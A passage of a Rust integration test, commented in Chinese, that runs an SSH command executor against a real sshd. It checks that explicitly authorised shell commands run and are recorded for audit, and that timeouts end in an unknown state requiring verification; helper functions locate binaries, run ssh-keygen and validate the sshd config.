        // 命令须跨远端 shell 语义成立（BSD sh 与 Windows OpenSSH 的 cmd.exe）：echo 两端皆可。
        let granted = SshTarget {
            command: "echo WHCODE-REAL-SSHD-OK".to_string(),
            allow_shell: true,
            ..restricted.clone()
        };
        let granted_report = run_command(&granted, &registry)
            .await
            .expect("显式授权路径必须返回报告");
        assert_eq!(
            granted_report.status,
            RuntimeExecutionStatus::Completed,
            "printf 必须真实执行：{}",
            granted_report.note
        );
        assert_eq!(granted_report.exit_code, Some(0));
        assert!(
            granted_report.stdout_tail.contains("WHCODE-REAL-SSHD-OK"),
            "显式授权路径必须内容回传：{}",
            granted_report.stdout_tail
        );
        assert!(
            granted_report.note.contains("shell-granted"),
            "显式授权必须写进结果说明供审计：{}",
            granted_report.note
        );

        // —— 六、探针：超时终止（有界超时对真实 sshd 成立）——
        // 挂起命令同样跨 shell：Windows 用 ping 轮询（v305 同款），BSD 用 sleep。
        // 用运行期判定（std::env::consts::OS）而非 cfg：平台 cfg 只允许出现在
        // whcode-platform（NFR-101，test_layering 强制）。
        let hang_command = if std::env::consts::OS == "windows" {
            "ping -n 30 127.0.0.1 > NUL"
        } else {
            "sleep 30"
        };
        let timed = SshTarget {
            command: hang_command.to_string(),
            allow_shell: true,
            timeout_ms: 1_500,
            ..restricted.clone()
        };
        let timed_report = run_command(&timed, &registry)
            .await
            .expect("超时探针必须返回报告");
        // SSH 路径超时＝三时点中断语义（未知终态、要求核对、禁止盲目重放，V-307 同源）；
        // 与子进程路径的 TimedOut 不同，这里以 Unknown 表达“已超时、结果不可知”。
        assert!(
            matches!(
                timed_report.status,
                RuntimeExecutionStatus::Unknown | RuntimeExecutionStatus::TimedOut
            ),
            "超时必须标记为不可知终态并要求核对：{}",
            timed_report.note
        );
        assert!(
            timed_report.note.contains("核对") || timed_report.note.contains("不得盲目重放"),
            "超时说明必须要求核对：{}",
            timed_report.note
        );

        println!(
            "REAL_SSHD_INTEROP: GO os={} config_level={config_level} sshd={sshd}",
            std::env::consts::OS
        );
        let _cleanup = std::fs::remove_dir_all(&dir);
    }

    /// 解析二进制绝对路径：POSIX 绝对候选仅在非 Windows 平台逐个 `is_file`
    /// （Windows 上 `/usr/bin/...` 会相对当前盘根解析、可能误命中），未命中再经 PATH
    /// 解析（unix `which`／Windows `where`，取首个非空行）；找不到返回 `None`。
    fn resolve_binary(absolute: &[&str], name: &str) -> Option<String> {
        let from_list = if std::env::consts::OS == "windows" {
            None
        } else {
            absolute
                .iter()
                .find(|bin| std::path::Path::new(bin).is_file())
                .map(|bin| (*bin).to_string())
        };
        from_list.or_else(|| {
            for resolver in ["which", "where"] {
                let output = std::process::Command::new(resolver).arg(name).output();
                if let Ok(output) = output
                    && output.status.success()
                {
                    let line = String::from_utf8_lossy(&output.stdout)
                        .lines()
                        .next()
                        .unwrap_or("")
                        .trim()
                        .to_string();
                    // 解析结果必须真实存在：Git Bash 的 which 会返回 POSIX 风格路径
                    // （/usr/bin/...），Rust 的 spawn 无法直接使用，必须丢弃。
                    if !line.is_empty() && std::path::Path::new(&line).is_file() {
                        return Some(line);
                    }
                }
            }
            None
        })
    }

    /// 静默运行外部命令（ssh-keygen）；失败即 panic——密钥对缺失时后续步骤无从谈起。
    fn run_quiet(bin: &str, args: &[&str]) {
        let output = std::process::Command::new(bin)
            .args(args)
            .output()
            .unwrap_or_else(|err| panic!("spawn {bin} 失败：{err}"));
        assert!(
            output.status.success(),
            "{bin} {args:?} 失败：{}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    /// `sshd -t -f <config>`：配置校验；返回错误原文供登记。
    fn validate_config(sshd: &str, config: &std::path::Path) -> Result<(), String> {
        let output = std::process::Command::new(sshd)
            .args(["-t", "-f", config.to_str().expect("配置路径必须是 UTF-8")])
            .output()
            .map_err(|err| format!("spawn sshd 失败：{err}"))?;
        if output.status.success() {
            Ok(())
        } else {
            Err(String::from_utf8_lossy(&output.stderr).trim().to_string())
        }
    }

    /// 当前用户名：`USER` 环境变量优先，回退 `id -un`，再回退 `root`（vmactions 默认）。
    fn current_user() -> String {
        if let Ok(user) = std::env::var("USER")
            && !user.trim().is_empty()
        {
            return user;
        }
        if let Ok(output) = std::process::Command::new("id").args(["-un"]).output()
            && output.status.success()
        {
            let name = String::from_utf8_lossy(&output.stdout).trim().to_string();
            if !name.is_empty() {
                return name;
            }
        }
        "root".to_string()
    }
}
